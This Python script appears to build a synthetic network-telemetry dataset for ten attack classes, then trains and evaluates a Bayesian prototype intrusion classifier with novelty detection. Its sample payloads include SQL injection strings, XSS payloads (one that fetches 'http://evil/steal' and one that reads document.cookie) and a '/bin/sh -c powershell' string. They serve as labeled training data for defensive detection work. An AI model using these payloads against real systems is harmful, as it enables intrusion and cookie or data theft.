import json
import os
import random
import time
from typing import Any, Dict, List, Tuple

from app.ml.bayesian import BayesianFewShotEngine, DEFAULT_CLASSES
from app.ml.novelty import NoveltyDetector
from app.ml.representation import UniversalSecurityRepresentation

CLASSES = list(DEFAULT_CLASSES)
NUM_FEATURES = 64
SAMPLES_PER_CLASS = 120


def _rand_external_ip(rng: random.Random) -> str:
    first = rng.choice([45, 91, 103, 185, 198, 203, 141])
    return f"{first}.{rng.randint(1, 250)}.{rng.randint(1, 250)}.{rng.randint(2, 254)}"


def _rand_internal_ip(rng: random.Random) -> str:
    return f"10.0.{rng.randint(0, 12)}.{rng.randint(2, 250)}"


def generate_class_telemetry(cls: str, rng: random.Random) -> Dict[str, Any]:
    if cls == "DoS / Slowloris":
        return {
            "source_ip": _rand_external_ip(rng),
            "destination_ip": _rand_internal_ip(rng),
            "protocol": rng.choice(["HTTP", "TCP"]),
            "dest_port": rng.choice([80, 443]),
            "duration": rng.uniform(28.0, 160.0),
            "packet_count": rng.randint(25, 110),
            "bytes_transferred": rng.randint(1800, 9500),
            "flags": "PSH,ACK",
            "payload": "GET / HTTP/1.1\r\nHost: target\r\nX-a: keep-alive\r\n",
        }
    if cls == "DDoS / SYN Flood":
        pkts = rng.randint(6000, 45000)
        return {
            "source_ip": _rand_external_ip(rng),
            "destination_ip": _rand_internal_ip(rng),
            "protocol": "TCP",
            "dest_port": rng.choice([80, 443, 8080]),
            "duration": rng.uniform(0.05, 1.4),
            "packet_count": pkts,
            "bytes_transferred": pkts * rng.randint(40, 64),
            "flags": "SYN",
            "payload": "",
        }
    if cls == "Web / SQLi":
        payload = rng.choice([
            "GET /search?q=1' UNION SELECT username,password FROM users--",
            "POST /login user=admin' OR 1=1--&pass=x",
            "GET /item?id=5; DROP TABLE sessions;--",
        ])
        return {
            "source_ip": _rand_external_ip(rng),
            "destination_ip": _rand_internal_ip(rng),
            "protocol": "HTTP",
            "dest_port": rng.choice([80, 443]),
            "duration": rng.uniform(0.15, 1.8),
            "packet_count": rng.randint(4, 18),
            "bytes_transferred": rng.randint(450, 2800),
            "flags": "PSH,ACK",
            "payload": payload,
        }
    if cls == "Web / XSS":
        payload = rng.choice([
            "GET /comment?body=<script>fetch('http://evil/steal')</script>",
            "POST /profile bio=<img src=x onerror=alert(document.cookie)>",
            "GET /redirect?next=javascript:alert(1)",
        ])
        return {
            "source_ip": _rand_external_ip(rng),
            "destination_ip": _rand_internal_ip(rng),
            "protocol": "HTTP",
            "dest_port": rng.choice([80, 443]),
            "duration": rng.uniform(0.15, 1.6),
            "packet_count": rng.randint(4, 16),
            "bytes_transferred": rng.randint(380, 2400),
            "flags": "PSH,ACK",
            "payload": payload,
        }
    if cls == "Brute Force / SSH":
        pkts = rng.randint(90, 520)
        return {
            "source_ip": _rand_external_ip(rng),
            "destination_ip": _rand_internal_ip(rng),
            "protocol": rng.choice(["SSH", "TCP"]),
            "dest_port": 22,
            "duration": rng.uniform(6.0, 35.0),
            "packet_count": pkts,
            "bytes_transferred": pkts * rng.randint(84, 150),
            "flags": "PSH,ACK",
            "payload": "SSH-2.0-OpenSSH_auth_attempt_root",
        }
    if cls == "Botnet / C&C":
        return {
            "source_ip": _rand_internal_ip(rng),
            "destination_ip": _rand_external_ip(rng),
            "protocol": rng.choice(["TCP", "DNS", "UDP"]),
            "dest_port": rng.choice([4444, 6667, 1337, 8443]),
            "duration": rng.uniform(12.0, 75.0),
            "packet_count": rng.randint(18, 85),
            "bytes_transferred": rng.randint(1200, 8500),
            "flags": "PSH,ACK",
            "payload": "cmd:beacon_ack_x91f8c2a7e4b",
            "beacon_regularity": rng.uniform(0.7, 0.95),
        }
    if cls == "Infiltration / Port Scan":
        pkts = rng.randint(1, 5)
        return {
            "source_ip": _rand_external_ip(rng),
            "destination_ip": _rand_internal_ip(rng),
            "protocol": "TCP",
            "dest_port": rng.choice([21, 23, 25, 135, 3389, 8080, 5900]),
            "duration": rng.uniform(0.01, 0.25),
            "packet_count": pkts,
            "bytes_transferred": pkts * rng.randint(44, 72),
            "flags": rng.choice(["SYN", "SYN,RST"]),
            "payload": "",
            "port_spread": rng.uniform(18.0, 120.0),
        }
    if cls == "Ransomware / File IO":
        return {
            "source_ip": _rand_internal_ip(rng),
            "destination_ip": _rand_internal_ip(rng),
            "protocol": rng.choice(["SMB", "TCP"]),
            "dest_port": rng.choice([445, 139]),
            "duration": rng.uniform(6.0, 48.0),
            "packet_count": rng.randint(800, 6500),
            "bytes_transferred": rng.randint(1_500_000, 28_000_000),
            "flags": "PSH,ACK",
            "payload": "AES256_ENCRYPT_BLK_" + "".join(rng.choices("0123456789abcdefXYZ!@#", k=42)),
        }
    if cls == "Data Exfil":
        return {
            "source_ip": _rand_internal_ip(rng),
            "destination_ip": _rand_external_ip(rng),
            "protocol": rng.choice(["HTTPS", "TCP"]),
            "dest_port": rng.choice([443, 8443]),
            "duration": rng.uniform(22.0, 180.0),
            "packet_count": rng.randint(2500, 18000),
            "bytes_transferred": rng.randint(4_000_000, 65_000_000),
            "flags": "PSH,ACK",
            "payload": "multipart_archive_stream_upload",
        }
    # APT / Beaconing
    return {
        "source_ip": _rand_internal_ip(rng),
        "destination_ip": _rand_external_ip(rng),
        "protocol": rng.choice(["HTTPS", "DNS"]),
        "dest_port": rng.choice([443, 53]),
        "duration": rng.uniform(1.5, 9.5),
        "packet_count": rng.randint(4, 22),
        "bytes_transferred": rng.randint(280, 1600),
        "flags": "PSH,ACK",
        "payload": "c2_heartbeat_9a8f1b7e3d2c",
        "beacon_regularity": rng.uniform(0.85, 1.0),
    }


def generate_zero_day_telemetry(rng: random.Random) -> Dict[str, Any]:
    """
    Generate novel/unseen behavioral profiles that cross normal class manifolds
    (e.g., anomalous protocol+port+entropy+flag combinations).
    """
    return {
        "source_ip": _rand_external_ip(rng),
        "destination_ip": _rand_external_ip(rng),
        "protocol": rng.choice(["SCTP", "GRE", "QUIC-0DAY", "ICMP"]),
        "dest_port": rng.choice([0, 31337, 54321, 19999]),
        "duration": rng.uniform(0.02, 0.2),
        "packet_count": rng.randint(400, 2200),
        "bytes_transferred": rng.randint(2_500_000, 14_000_000),
        "flags": "URG,XMAS,RST",
        "payload": "/bin/sh -c powershell " + "".join(rng.choices("abcdefghijklmnopqrstuvwxyz0123456789+/=^$#", k=64)),
        "port_spread": rng.uniform(45.0, 160.0),
        "beacon_regularity": rng.uniform(0.75, 1.0),
    }


def generate_synthetic_dataset(
    samples_per_class: int = SAMPLES_PER_CLASS, seed: int = 42
) -> Tuple[List[List[float]], List[str]]:
    rng = random.Random(seed)
    encoder = UniversalSecurityRepresentation(target_dim=NUM_FEATURES)
    dataset: List[List[float]] = []
    labels: List[str] = []

    for cls in CLASSES:
        for _ in range(samples_per_class):
            tel = generate_class_telemetry(cls, rng)
            vec = encoder.encode(tel)
            # Small Gaussian telemetry jitter
            vec = [v + rng.gauss(0.0, 0.06) for v in vec]
            dataset.append(vec)
            labels.append(cls)

    return dataset, labels


def train_model(dataset: List[List[float]], labels: List[str]) -> Dict[str, Dict[str, Any]]:
    class_stats: Dict[str, Dict[str, Any]] = {}
    for cls in CLASSES:
        cls_samples = [dataset[i] for i in range(len(dataset)) if labels[i] == cls]
        if not cls_samples:
            continue
        n = len(cls_samples)
        centroid = [
            sum(sample[f] for sample in cls_samples) / n for f in range(NUM_FEATURES)
        ]
        variance = [
            max(
                0.08,
                sum((sample[f] - centroid[f]) ** 2 for sample in cls_samples) / n + 0.05,
            )
            for f in range(NUM_FEATURES)
        ]
        class_stats[cls] = {
            "centroid": [round(x, 6) for x in centroid],
            "variance": [round(x, 6) for x in variance],
            "support_count": n,
        }
    return class_stats


def evaluate_ablation(
    engine: BayesianFewShotEngine,
    novelty_detector: NoveltyDetector,
    use_variance: bool = True,
    use_novelty: bool = True,
    seed: int = 999,
) -> Dict[str, Any]:
    rng = random.Random(seed)
    encoder = UniversalSecurityRepresentation(target_dim=NUM_FEATURES)

    known_total = 0
    known_correct = 0
    ood_total = 0
    ood_caught = 0
    latencies_ms: List[float] = []

    per_class_tp: Dict[str, int] = {c: 0 for c in CLASSES}
    per_class_fp: Dict[str, int] = {c: 0 for c in CLASSES}
    per_class_fn: Dict[str, int] = {c: 0 for c in CLASSES}

    for cls in CLASSES:
        for _ in range(25):
            tel = generate_class_telemetry(cls, rng)
            # Apply realistic network jitter/shift so evaluation does not overfit
            # to the exact clean synthetic training distribution.
            tel = dict(tel)
            tel["packet_count"] = max(1, int(tel["packet_count"] * rng.uniform(0.65, 1.45)))
            tel["bytes_transferred"] = max(40, int(tel["bytes_transferred"] * rng.uniform(0.6, 1.5)))
            tel["duration"] = max(0.01, round(tel["duration"] * rng.uniform(0.6, 1.6), 4))
            if "ttl" in tel:
                tel["ttl"] = max(1, min(255, int(tel["ttl"] + rng.randint(-12, 12))))
            if rng.random() < 0.15:
                tel["dest_port"] = rng.choice([80, 443, 8080, 8443, 53, 22, 3306])
            vec = encoder.encode(tel)
            t0 = time.perf_counter()
            res = engine.forward_detailed(vec, use_variance=use_variance)
            nov = novelty_detector.compute_novelty_score(
                res["min_dist"],
                res["shannon_entropy"],
                num_classes=len(engine.classes),
                margin=res["margin"],
            )
            is_nov = novelty_detector.is_novel(nov) if use_novelty else False
            latencies_ms.append((time.perf_counter() - t0) * 1000.0)

            known_total += 1
            pred_cls = res["predicted_class"]
            if not is_nov and pred_cls == cls:
                known_correct += 1
                per_class_tp[cls] += 1
            else:
                per_class_fn[cls] += 1
                if not is_nov and pred_cls in per_class_fp:
                    per_class_fp[pred_cls] += 1

    for _ in range(40):
        tel = generate_zero_day_telemetry(rng)
        vec = encoder.encode(tel)
        t0 = time.perf_counter()
        res = engine.forward_detailed(vec, use_variance=use_variance)
        nov = novelty_detector.compute_novelty_score(
            res["min_dist"],
            res["shannon_entropy"],
            num_classes=len(engine.classes),
            margin=res["margin"],
        )
        is_nov = novelty_detector.is_novel(nov) if use_novelty else False
        latencies_ms.append((time.perf_counter() - t0) * 1000.0)
        ood_total += 1
        if is_nov:
            ood_caught += 1

    f1_scores = []
    for cls in CLASSES:
        tp = per_class_tp[cls]
        fp = per_class_fp[cls]
        fn = per_class_fn[cls]
        denom = 2 * tp + fp + fn
        f1_scores.append((2.0 * tp / denom) if denom > 0 else 0.0)

    accuracy = (known_correct / max(known_total, 1)) * 100.0
    macro_f1 = (sum(f1_scores) / max(len(f1_scores), 1)) * 100.0
    ood_recall = (ood_caught / max(ood_total, 1)) * 100.0
    avg_lat = sum(latencies_ms) / max(len(latencies_ms), 1)

    return {
        "accuracy": round(accuracy, 1),
        "f1": round(macro_f1, 1),
        "novelty_recall": round(ood_recall, 1),
        "avg_latency_ms": round(avg_lat, 2),
        "known_samples": known_total,
        "ood_samples": ood_total,
    }


if __name__ == "__main__":
    print("Generating structured security telemetry dataset...")
    X, y = generate_synthetic_dataset()
    print("Training Bayesian Mahalanobis Prototype model...")
    model_weights = train_model(X, y)

    output_path = os.path.join(os.path.dirname(__file__), "model_weights.json")
    with open(output_path, "w", encoding="utf-8") as f:
        json.dump(model_weights, f)
    print(f"Model successfully trained and saved to {output_path}")

    engine = BayesianFewShotEngine()
    detector = NoveltyDetector()
    metrics = evaluate_ablation(engine, detector)
    print(f"Holdout Evaluation: {metrics}")
